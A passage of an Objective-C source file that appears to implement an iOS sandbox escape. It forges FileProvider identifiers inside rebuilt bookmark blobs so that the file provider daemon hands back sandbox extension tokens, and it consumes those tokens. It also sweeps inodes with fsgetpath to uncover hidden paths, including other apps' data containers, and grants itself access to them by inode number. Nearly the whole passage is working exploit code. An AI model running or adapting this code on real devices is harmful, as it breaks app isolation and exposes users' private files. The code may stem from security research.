    return sandbox_extension_consume((const char *)z.bytes);
}

static NSData *BookmarkFor(NSString *path, NSString **outErr) {
    NSError *e = nil;
    NSData *bm = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0
                                       includingResourceValuesForKeys:nil
                                                        relativeToURL:nil error:&e];
    if (!bm.length && outErr)
        *outErr = [NSString stringWithFormat:@"%@ %ld", e.domain, (long)e.code];
    return bm;
}

#pragma mark - bookmark blob structure

static uint32_t BMRead32(NSData *d, NSUInteger off, BOOL *ok) {
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v = 0;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

#pragma mark - bookmark record lookup

/// Record offset for a TOC key, or UINT32_MAX. Walks the whole TOC chain.
static uint32_t BMKeyOffset(NSData *bm, NSUInteger hdr, uint32_t key) {
    BOOL ok = YES;
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next  = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(bm, e, &ok);
            uint32_t o = BMRead32(bm, e + 4, &ok);
            if (!ok) break;
            if (k == key) return o;
        }
        tocOff = next;
    }
    return UINT32_MAX;
}

#pragma mark - bookmark serializer

/// Re-serializes a bookmark, preserving its header and TOC chain. Array records (0x0601)
/// hold child offsets, so children are emitted first and the offsets rewritten.
static uint32_t BMEmit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOff, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad);

/// Appends one record and returns its new offset (relative to hdr).
static uint32_t BMAppend(NSMutableData *body, uint32_t type, const void *data, uint32_t len) {
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    uint32_t off = (uint32_t)body.length;
    uint32_t l = OSSwapHostToLittleInt32(len), t = OSSwapHostToLittleInt32(type);
    [body appendBytes:&l length:4];
    [body appendBytes:&t length:4];
    if (len) [body appendBytes:data length:len];
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    return off;
}

static uint32_t BMEmit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOff, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad) {
    if (*bad) return 0;
    // The leaf is emitted fresh, at its new length, and must not be memoised
    // against the old offset in case the same string record is shared.
    if (oldOff == leafOldOff && leafReplacement) {
        return BMAppend(body, leafType, leafReplacement.bytes, (uint32_t)leafReplacement.length);
    }
    NSNumber *seen = memo[@(oldOff)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = hdr + oldOff;
    uint32_t len  = BMRead32(src, base, &ok);
    uint32_t type = BMRead32(src, base + 4, &ok);
    if (!ok || base + 8 + len > src.length) { *bad = YES; return 0; }

    uint32_t newOff;
    if (type == 0x0601) {
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= len; i += 4) {
            uint32_t c = BMRead32(src, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(BMEmit(src, hdr, c, body, memo, leafOldOff, leafReplacement,
                                        leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offs = [NSMutableData data];
        for (NSNumber *n in children) {
            uint32_t v = OSSwapHostToLittleInt32(n.unsignedIntValue);
            [offs appendBytes:&v length:4];
        }
        newOff = BMAppend(body, 0x0601, offs.bytes, (uint32_t)offs.length);
    } else {
        newOff = BMAppend(body, type, (const uint8_t *)src.bytes + base + 8, len);
    }
    memo[@(oldOff)] = @(newOff);
    return newOff;
}

#pragma mark - the FileProvider item identifier (bookmark key 0x2070)

/// Raw bytes of the record a TOC key points at, with its type. Nil when the key is absent.
static NSData *BMRecordFor(NSData *bm, uint32_t key, uint32_t *outType) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok) return nil;
    uint32_t off = BMKeyOffset(bm, hdr, key);
    if (off == UINT32_MAX) return nil;
    NSUInteger base = hdr + off;
    uint32_t len  = BMRead32(bm, base, &ok);
    uint32_t type = BMRead32(bm, base + 4, &ok);
    if (!ok || base + 8 + len > bm.length) return nil;
    if (outType) *outType = type;
    return [bm subdataWithRange:NSMakeRange(base + 8, len)];
}

/// Full rebuild replacing ONE TOC key's record wholesale (any length/type), or dropping it.

static NSData *RebuildWithKey(NSData *src, uint32_t key, NSData *newRec,
                              uint32_t newType, BOOL drop, NSString **err) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) { if (err) *err = @"bad header"; return nil; }
    uint32_t targetOff = BMKeyOffset(src, hdr, key);
    if (targetOff == UINT32_MAX && drop) {
        if (err) *err = [NSString stringWithFormat:@"key 0x%04x absent", key];
        return nil;
    }

    NSMutableArray *tocIDs = [NSMutableArray array], *tocEntries = [NSMutableArray array];
    uint32_t tocOff = BMRead32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = BMRead32(src, t + 8, &ok), next = BMRead32(src, t + 12, &ok);
        uint32_t count = BMRead32(src, t + 16, &ok);
        if (!ok || count > 256) { if (err) *err = @"bad TOC"; return nil; }
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(src, e, &ok), o = BMRead32(src, e + 4, &ok);
            if (!ok) { if (err) *err = @"bad TOC entry"; return nil; }
            if (drop && k == key) continue;
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) { if (err) *err = @"no TOC"; return nil; }
    if (targetOff == UINT32_MAX && newRec) {
        NSMutableArray *primary = tocEntries[0];
        if (primary.count >= 256) { if (err) *err = @"primary TOC full"; return nil; }
        [primary addObject:@[@(key), @(UINT32_MAX)]];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t k = [kv[0] unsignedIntValue], o = [kv[1] unsignedIntValue];
            uint32_t n = BMEmit(src, hdr, o, body, memo,
                                newRec ? targetOff : UINT32_MAX, newRec, newType, &bad);
            if (bad) { if (err) *err = @"record walk failed"; return nil; }
            [ne addObject:@[@(k), @(n)]];
        }
        [newEntries addObject:ne];
    }

    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count, size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe, tid = [tocIDs[i] unsignedIntValue], next = 0, v;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4)
                        withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *outBM = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [outBM appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)outBM.length);
    [outBM replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return outBM;
}

/// Resolve and report which URL came back - the whole point of the swap tests is WHICH
/// path the daemon hands back, not merely whether it succeeded.


/// Swap one `fp:` identifier's item component, keeping everything else - including the
/// 32-byte base64 prefix - byte for byte.


static NSString *FPIDMake(NSString *blob, NSString *provider, NSString *domain, NSString *item) {
    return [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, provider, domain, item];
}

#pragma mark - fsgetpath

#include <sys/syscall.h>
#include <sys/mount.h>

#ifndef SYS_fsgetpath
#define SYS_fsgetpath 557
#endif

/// fsgetpath(buf, buflen, fsid*, objid) -> length, or -1/errno.
static long FsGetPath(char *buf, size_t len, fsid_t fsid, uint64_t objid) {
    return syscall(SYS_fsgetpath, buf, len, &fsid, objid);
}

#pragma mark - inode sweep as a capability

static NSArray<NSDictionary *> *gSweep = nil;

static NSLock *SweepLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

static NSArray<NSDictionary *> *SweepSnapshot(void) {
    NSLock *lock = SweepLock();
    [lock lock];
    NSArray<NSDictionary *> *snapshot = gSweep;
    [lock unlock];
    return snapshot;
}

NSDictionary *hd_inode_sweep(unsigned long long maxInodes, double seconds) {
    struct statfs sfs;
    if (statfs("/private/var/mobile", &sfs) != 0)
        return @{ @"tried": @0, @"resolved": @0, @"hidden": @0, @"elapsed": @0,
                  @"categories": @[], @"paths": @[] };
    fsid_t fsid = sfs.f_fsid;
    NSString *ourContainer = [[[NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES) firstObject]
        stringByDeletingLastPathComponent] copy];

    NSMutableArray<NSDictionary *> *paths = [NSMutableArray array];
    NSDate *t0 = [NSDate date];
    unsigned long long tried = 0, resolved = 0, hidden = 0;
    char buf[PATH_MAX];

    // name -> @[total, hidden, NSMutableArray samples]
    NSMutableDictionary *cats = [NSMutableDictionary dictionary];
    void (^bump)(NSString *, BOOL, NSString *) = ^(NSString *cat, BOOL isHidden, NSString *p) {
        NSMutableArray *c = cats[cat];
        if (!c) { c = [NSMutableArray arrayWithObjects:@0, @0, [NSMutableArray array], nil]; cats[cat] = c; }
        c[0] = @([c[0] unsignedLongLongValue] + 1);
        if (isHidden) {
            c[1] = @([c[1] unsignedLongLongValue] + 1);
            NSMutableArray *samples = c[2];
            if (samples.count < 8) [samples addObject:p];
        }
    };

    for (unsigned long long ino = 1; ino <= maxInodes; ino++) {
        if (-[t0 timeIntervalSinceNow] > seconds) break;
        tried++;
        if (FsGetPath(buf, sizeof(buf), fsid, ino) < 0) continue;
        resolved++;
        NSString *p = @(buf);
        if (!p) continue;
        struct stat st;
        BOOL accessible = (lstat(p.fileSystemRepresentation, &st) == 0);
        if (!accessible) hidden++;

        NSString *cat;
        if (ourContainer.length && [p hasPrefix:ourContainer]) {
            cat = @"our own container";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Data/Application/"]) {
            cat = @"other apps' data containers";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Shared/AppGroup/"]) {
            cat = @"app groups";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Data/PluginKitPlugin/"]) {
            cat = @"app extensions";
        } else if ([p hasPrefix:@"/private/var/mobile/Library/"]) {
            cat = @"user Library";
        } else if ([p hasPrefix:@"/private/var/mobile/Media/"]) {
            cat = @"user Media";
        } else {
            cat = @"other";
        }
        bump(cat, !accessible, p);

        [paths addObject:@{ @"ino": @(ino), @"path": p, @"accessible": @(accessible) }];
    }

    NSMutableArray *catsOut = [NSMutableArray array];
    for (NSString *k in [cats.allKeys sortedArrayUsingComparator:^NSComparisonResult(NSString *a, NSString *b) {
        return [cats[b][0] compare:cats[a][0]];
    }]) {
        NSArray *c = cats[k];
        [catsOut addObject:@{ @"name": k, @"total": c[0], @"hidden": c[1], @"samples": c[2] }];
    }

    double el = -[t0 timeIntervalSinceNow];
    L(@"inode sweep: %llu tried, %llu resolved, %llu hidden, %.2fs", tried, resolved, hidden, el);
    for (NSDictionary *c in catsOut)
        L(@"   %-32s total %@  hidden %@", [c[@"name"] UTF8String], c[@"total"], c[@"hidden"]);

    NSArray<NSDictionary *> *completed = [paths copy];
    NSLock *lock = SweepLock();
    [lock lock];
    gSweep = completed;
    [lock unlock];

    return @{ @"tried": @(tried), @"resolved": @(resolved), @"hidden": @(hidden),
              @"elapsed": @(el), @"categories": catsOut, @"paths": completed };
}

/// A carrier bookmark plus the two identifier components we must reuse verbatim: the
/// prefix (ignored by the daemon but structurally required) and a REAL domain UUID.
///
/// Success is cached forever; failure is NOT. The first attempt can lose a race with
/// daemon startup (or with the connection itself), and caching that failure used to
/// poison every later grant until the app was relaunched. A failed attempt is retried
/// at most once every 3s so a broken carrier cannot turn each tap into an 8s stall.
static NSData *gCarrierBM = nil;
static NSString *gCarrierBlob = nil, *gCarrierDomain = nil, *gCarrierError = nil;
static NSTimeInterval gCarrierFailedAt = 0;

static NSLock *CarrierLock(void) {
    static NSLock *l;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ l = [NSLock new]; });
    return l;
}

static BOOL FPCarrier(NSData **outBM, NSString **outBlob, NSString **outDomain,
                      NSString **outErr) {
    NSLock *lock = CarrierLock();
    [lock lock];
    NSTimeInterval now = [NSDate timeIntervalSinceReferenceDate];
    if (!gCarrierBM && (gCarrierFailedAt == 0 || now - gCarrierFailedAt > 3.0)) {
        NSString *err = nil;
        NSDictionary *gr = hd_grant(@"/private/var/mobile/Library/Mobile Documents");
        if (![gr[@"ok"] boolValue]) {
            err = [NSString stringWithFormat:@"grant Mobile Documents [%@]: %@",
                   gr[@"stage"] ?: @"?", gr[@"error"] ?: @"?"];
        } else {
            NSData *b = BookmarkFor(@"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs", &err);
            NSData *rec = b.length ? BMRecordFor(b, 0x2070, NULL) : nil;
            NSString *fpid = rec ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
            NSArray *p = [fpid componentsSeparatedByString:@"/"];
            if (p.count >= 4) {
                gCarrierBM = b;
                gCarrierBlob = p[1];
                gCarrierDomain = p[3];
                gCarrierError = nil;
            } else {
                err = fpid.length
                    ? [NSString stringWithFormat:@"carrier fpid shape: %@", fpid]
                    : @"carrier bookmark has no fp identifier";
            }
        }
        if (!gCarrierBM) {
            gCarrierError = err ?: @"carrier unavailable";
            gCarrierFailedAt = now;
            L(@"carrier: %@", gCarrierError);
        } else {
            gCarrierFailedAt = 0;
            L(@"carrier: ready (blob %lu B)", (unsigned long)gCarrierBlob.length);
        }
    }
    NSData *bm = gCarrierBM;
    NSString *blob = gCarrierBlob, *dom = gCarrierDomain, *err = gCarrierError;
    [lock unlock];
    if (!bm) {
        if (outErr) *outErr = err ?: @"carrier unavailable";
        return NO;
    }
    if (outBM) *outBM = bm;
    if (outBlob) *outBlob = blob;
    if (outDomain) *outDomain = dom;
    if (outErr) *outErr = nil;
    return YES;
}


static NSDictionary *ProbeProviderDomainTimeout(NSString *prov, NSString *domOverride,
                                                NSString *item, NSTimeInterval timeout) {
    NSData *bm; NSString *blob, *dom, *carrierErr = nil;
    if (!FPCarrier(&bm, &blob, &dom, &carrierErr))
        return @{ @"provider": prov, @"state": @"error",
                  @"error": [NSString stringWithFormat:@"no carrier: %@", carrierErr ?: @"?"] };
    // nil means "reuse the carrier domain"; an empty string is a real empty
    // domain and must serialize as `provider//item`. The old length check made
    // every intended empty-domain probe silently reuse CloudDocs' UUID.
    if (domOverride != nil) dom = domOverride;
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, prov, dom, item];
    NSString *er = nil;
    NSData *forged = RebuildWithKey(bm, 0x2070, [fpid dataUsingEncoding:NSUTF8StringEncoding],
                                    0x0101, NO, &er);
    if (!forged)
        return @{ @"provider": prov, @"state": @"error", @"error": er ?: @"rebuild failed" };
    NSString *u = nil, *err = nil; NSData *sc = nil;
    if (!ResolveOnceTimeout(forged, &u, &sc, &err, timeout)) {
        // -2001 no such provider; -2014 invalid provider; -1005 answered without item.
        // Timeouts and unrelated errors are not evidence that a provider is absent.
        BOOL registered = [err containsString:@"-1005"];
        BOOL absent = [err containsString:@"-2001"] || [err containsString:@"-2014"];
        NSString *state = registered ? @"registered" : absent ? @"absent" : @"error";
        return @{ @"provider": prov, @"state": state, @"error": err ?: @"?" };
    }
    ConsumeScope(sc);
    NSString *real = NormalizedPrivatePath(u);
    long entries = -1;
    DIR *d = opendir(real.fileSystemRepresentation);
    if (d) {
        entries = 0;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
            entries++;
        }
        closedir(d);
    }
    return @{ @"provider": prov, @"state": @"granted", @"path": real, @"url": u ?: @"",
              @"tokenClass": TokenClass(sc), @"tokenBytes": @(sc.length),
              @"writable": @(access(real.fileSystemRepresentation, W_OK) == 0),
              @"entries": @(entries), @"item": item };
}

static NSDictionary *ProbeProviderDomain(NSString *prov, NSString *domOverride, NSString *item) {
    return ProbeProviderDomainTimeout(prov, domOverride, item, 8);
}

#pragma mark - granting by inode, and the whole-volume browser

/// path -> inode, built from the sweep. fsgetpath names paths the sandbox hides, so this
/// map covers targets we cannot `stat` and therefore cannot bookmark by path at all.
static NSDictionary<NSString *, NSNumber *> *gInoOf = nil;

static NSDictionary<NSString *, NSNumber *> *BuildInoMap(void) {
    // Built exactly once from one completed sweep snapshot. dispatch_once blocks the
    // second caller until the immutable map is fully published.
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSArray<NSDictionary *> *paths = SweepSnapshot();
        if (!paths.count) paths = hd_inode_sweep(1200000, 10)[@"paths"];
        NSMutableDictionary *m = [NSMutableDictionary dictionary];
        for (NSDictionary *en in paths) {
            NSString *p = en[@"path"];
            if (!p) continue;
            m[p] = en[@"ino"];
            // fsgetpath reports /private/var/...; callers often hold the /var/... spelling.
            if ([p hasPrefix:@"/private"]) m[[p substringFromIndex:8]] = en[@"ino"];
            else m[[@"/private" stringByAppendingString:p]] = en[@"ino"];
        }
        gInoOf = [m copy];
        L(@"inode map: %lu paths", (unsigned long)gInoOf.count);
    });
    return gInoOf;
}

/// Grant a path through the LocalStorage provider's `fid=<inode>` item namespace rather
/// than through a path bookmark. Works on paths that cannot be stat'd, which is the whole
/// point: those cannot be bookmarked by path at all.
static unsigned long long ResolveInodeByWalk(NSString *path);

NSDictionary *hd_fid_grant(NSString *path) {
    if (!gProxy || gConnDead) hd_connect();
    // A path the process can already stat needs no sweep: take the inode straight
    // from lstat. Building the 1.2M-entry map costs seconds and hundreds of MB;
    // after the first grant its children are stat'able, so browsing stays cheap.
    NSNumber *ino = nil;
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) == 0) ino = @(st.st_ino);
    if (!ino) {
        NSDictionary<NSString *, NSNumber *> *map = BuildInoMap();
        ino = map[path];
    }
    if (!ino) {
        unsigned long long walked = ResolveInodeByWalk(path);
        if (walked) ino = @(walked);
    }
    if (!ino)
        return @{ @"ok": @NO, @"path": path, @"stage": @"no-inode",
                  @"detail": @"the sweep never named this path, so its inode is unknown" };
    NSDictionary *r = ProbeProviderDomain(@"com.apple.FileProvider.LocalStorage", @"",
                                          [NSString stringWithFormat:@"fid=%@", ino]);
    BOOL ok = [r[@"state"] isEqualToString:@"granted"];
    return @{ @"ok": @(ok), @"path": path, @"ino": ino,
              @"resolved": r[@"path"] ?: @"", @"tokenClass": r[@"tokenClass"] ?: @"none",
              @"tokenBytes": r[@"tokenBytes"] ?: @0, @"writable": r[@"writable"] ?: @NO,
              @"entries": r[@"entries"] ?: @(-1),
              @"stage": ok ? @"done" : @"refused", @"detail": r[@"error"] ?: @"" };
}

/// Grant one inode through the LocalStorage fid= namespace. On success the scope is
/// consumed inside ProbeProviderDomain, so the path is openable process-wide afterwards.
static NSDictionary *GrantFid(unsigned long long ino) {
    return ProbeProviderDomain(@"com.apple.FileProvider.LocalStorage", @"",
                               [NSString stringWithFormat:@"fid=%llu", ino]);
}

static unsigned long long ResolveInodeByWalk(NSString *path) {
    NSDictionary<NSString *, NSNumber *> *map = BuildInoMap();
    NSNumber *known = map[path];
    if (known) return known.unsignedLongLongValue;

    NSArray<NSString *> *comps = path.pathComponents;   // "/","private","var","mobile",...
    NSString *anchor = nil; unsigned long long anchorIno = 0; NSUInteger anchorIdx = 0;

    // Deepest ancestor already in the sweep map.
    for (NSInteger i = (NSInteger)comps.count - 1; i >= 1; i--) {
        NSString *a = [NSString pathWithComponents:
                       [comps subarrayWithRange:NSMakeRange(0, (NSUInteger)i)]];
        NSNumber *n = map[a];
        if (n) { anchor = a; anchorIno = n.unsignedLongLongValue; anchorIdx = (NSUInteger)i; break; }
    }
    // Bootstrap from the Data-volume home if nothing above the leaf was swept.
    if (!anchor) {
        for (NSString *boot in @[@"/private/var/mobile", @"/private/var"]) {
            if (![path hasPrefix:boot]) continue;
            for (unsigned long long i = 1; i <= 512; i++) {
                NSDictionary *r = GrantFid(i);
                if ([r[@"state"] isEqualToString:@"granted"] && [r[@"path"] isEqualToString:boot]) {
                    anchor = boot; anchorIno = i; anchorIdx = boot.pathComponents.count; break;
                }
            }
            if (anchor) break;
        }
    }
    if (!anchor) return 0;

    unsigned long long curIno = anchorIno;
    NSString *curPath = anchor;
    for (NSUInteger i = anchorIdx; i < comps.count; i++) {
        NSString *want = comps[i];
        if (![GrantFid(curIno)[@"state"] isEqualToString:@"granted"]) return 0;
        DIR *d = opendir(curPath.fileSystemRepresentation);
        if (!d) return 0;
        unsigned long long next = 0;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (!strcmp(e->d_name, want.fileSystemRepresentation)) { next = e->d_ino; break; }
        }
        closedir(d);
        if (!next) return 0;
        curIno = next;
        curPath = [curPath stringByAppendingPathComponent:want];
        // Deliberately not caching into gInoOf: after BuildInoMap publishes it, the map is
        // read concurrently by hd_fid_grant on other tasks, and writing it
        // here would be a mutation-during-read abort. Re-walking a shared parent is cheap.
    }
    return curIno;
}


#pragma mark - bookmark diagnostics

/// Helper: collect every TOC key and its record bytes from a bookmark.
static NSDictionary<NSNumber *, NSArray *> *BMAllKeys(NSData *bm) {
    NSMutableDictionary *out = [NSMutableDictionary dictionary];
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok || hdr < 16 || hdr > bm.length) return out;
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t key = BMRead32(bm, e, &ok);
            (void)BMRead32(bm, e + 4, &ok);
            if (!ok) break;
            uint32_t type = 0;
            NSData *rec = BMRecordFor(bm, key, &type);
            if (rec) out[@(key)] = @[@(type), rec];
        }
        tocOff = next;
    }
    return out;
}

#pragma mark - reply bookmark, wrapper, and error shape

static id ErrorValueDescription(id value) {
    if (!value) return [NSNull null];
    if ([value isKindOfClass:NSURL.class]) return [value path] ?: [value absoluteString];
    if ([value isKindOfClass:NSData.class])
        return [NSString stringWithFormat:@"<NSData %lu bytes>", (unsigned long)[value length]];
    if ([value isKindOfClass:NSString.class] || [value isKindOfClass:NSNumber.class]) return value;
    if ([value isKindOfClass:NSError.class])
        return [NSString stringWithFormat:@"NSError %@ %ld", [value domain], (long)[value code]];
    NSString *description = [[value description] ?: @"<nil>" copy];
    return description.length <= 1000 ? description : [description substringToIndex:1000];
}

static NSArray<NSDictionary *> *ErrorChain(NSError *error) {
    NSMutableArray<NSDictionary *> *chain = [NSMutableArray array];
    NSError *current = error;
    for (NSUInteger depth = 0; current && depth < 8; depth++) {
        NSMutableDictionary *info = [NSMutableDictionary dictionary];
        for (id key in current.userInfo) {
            id value = current.userInfo[key];
            info[[key description]] = [key isEqual:NSUnderlyingErrorKey]
                ? ErrorValueDescription(value) : ErrorValueDescription(value);
        }
        [chain addObject:@{
            @"domain": current.domain,
            @"code": @(current.code),
            @"userInfo": info,
        }];
        current = current.userInfo[NSUnderlyingErrorKey];
        if (![current isKindOfClass:NSError.class]) break;
    }
    return chain;
}

static NSArray<NSString *> *BookmarkKeySummary(NSData *bm) {
    NSDictionary<NSNumber *, NSArray *> *keys = BMAllKeys(bm);
    NSMutableArray<NSString *> *out = [NSMutableArray array];
    for (NSNumber *key in [keys.allKeys sortedArrayUsingSelector:@selector(compare:)]) {
        NSArray *record = keys[key];
        [out addObject:[NSString stringWithFormat:@"0x%04x/0x%04x/%lu",
            key.unsignedIntValue, [record[0] unsignedIntValue],
            (unsigned long)[record[1] length]]];
    }
    return out;
}

static NSDictionary *ReplyShapeResolveWithReplyTimeout(NSData *bm, NSString *label, NSData **outReply,
                                                        NSTimeInterval timeout, BOOL releaseScopes) {
    if (!bm.length) return @{ @"label": label, @"state": @"no-bookmark" };
    __block id wrapper = nil;
    __block NSData *reply = nil;
    __block NSError *replyError = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *b, NSError *e) {
        wrapper = w;
        reply = b;
        replyError = e;
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(timeout * NSEC_PER_SEC))) != 0)
        return @{ @"label": label, @"state": @"timeout" };

    NSData *scope = nil, *promiseScope = nil, *originalScope = nil;
    NSString *url = nil, *promiseURL = nil, *originalURL = nil;
    id originalWrapper = nil;
    @try {
        scope = [wrapper valueForKey:@"scope"];
        url = [[wrapper valueForKey:@"url"] path];
        promiseScope = [wrapper valueForKey:@"promiseScope"];
        promiseURL = [[wrapper valueForKey:@"promiseURL"] path];
        originalWrapper = [wrapper valueForKey:@"originalDocumentURLWrapper"];
        originalScope = [originalWrapper valueForKey:@"scope"];
        originalURL = [[originalWrapper valueForKey:@"url"] path];
    } @catch (NSException *ex) {
        return @{ @"label": label, @"state": @"kvc-error", @"error": ex.reason };
    }

    NSData *replyFPIDData = BMRecordFor(reply, 0x2070, NULL);
    NSString *replyFPID = replyFPIDData.length
        ? [[NSString alloc] initWithData:replyFPIDData encoding:NSUTF8StringEncoding] : nil;
    NSData *inputFPIDData = BMRecordFor(bm, 0x2070, NULL);
    NSString *inputFPID = inputFPIDData.length
        ? [[NSString alloc] initWithData:inputFPIDData encoding:NSUTF8StringEncoding] : nil;
    char magic[5] = {0};
    if (reply.length >= 4) [reply getBytes:magic range:NSMakeRange(0, 4)];

    NSMutableDictionary *row = [NSMutableDictionary dictionaryWithDictionary:@{
        @"label": label,
        @"state": wrapper ? @"wrapper" : @"refused",
        @"error": replyError.localizedDescription ?: @"",
        @"errorChain": ErrorChain(replyError),
        @"wrapperClass": wrapper ? NSStringFromClass([wrapper class]) : @"",
        @"url": NormalizedPrivatePath(url),
        @"tokenClass": TokenClass(scope),
        @"tokenBytes": @(scope.length),
        @"tokenPreview": TokenPreview(scope),
        @"promiseURL": NormalizedPrivatePath(promiseURL),
        @"promiseBytes": @(promiseScope.length),
        @"originalURL": NormalizedPrivatePath(originalURL),
        @"originalBytes": @(originalScope.length),
        @"inputBytes": @(bm.length),
        @"inputFPID": inputFPID ?: @"",
        @"inputKeys": BookmarkKeySummary(bm),
        @"replyBytes": @(reply.length),
        @"replyPresent": @(reply != nil),
        @"replyEqualsInput": @([reply isEqualToData:bm]),
        @"replyMagic": reply.length >= 4 ? @(magic) : @"",
        @"replyFPID": replyFPID ?: @"",
        @"replyRootFlagBytes": @(BMRecordFor(reply, 0x2030, NULL).length),
        @"replyNestedVolumeBytes": @(BMRecordFor(reply, 0x2040, NULL).length),
        @"replyKeys": BookmarkKeySummary(reply),
    }];
    if (outReply) *outReply = reply;
    int releaseErrors = 0;
    if (scope.length) {
        int64_t handle = ConsumeScope(scope);
        if (releaseScopes && handle >= 0) releaseErrors += sandbox_extension_release(handle) != 0;
    }
    if (promiseScope.length) {
        int64_t handle = ConsumeScope(promiseScope);
        if (releaseScopes && handle >= 0) releaseErrors += sandbox_extension_release(handle) != 0;
    }
    if (originalScope.length) {
        int64_t handle = ConsumeScope(originalScope);
        if (releaseScopes && handle >= 0) releaseErrors += sandbox_extension_release(handle) != 0;
    }
    if (releaseScopes) row[@"releaseErrorCount"] = @(releaseErrors);
    return row;
}

static NSDictionary *ReplyShapeResolveWithReply(NSData *bm, NSString *label, NSData **outReply) {
    return ReplyShapeResolveWithReplyTimeout(bm, label, outReply, 5, NO);
}

static NSDictionary *ReplyShapeResolve(NSData *bm, NSString *label) {
    return ReplyShapeResolveWithReply(bm, label, NULL);
}

#pragma mark - relative path traversal probes

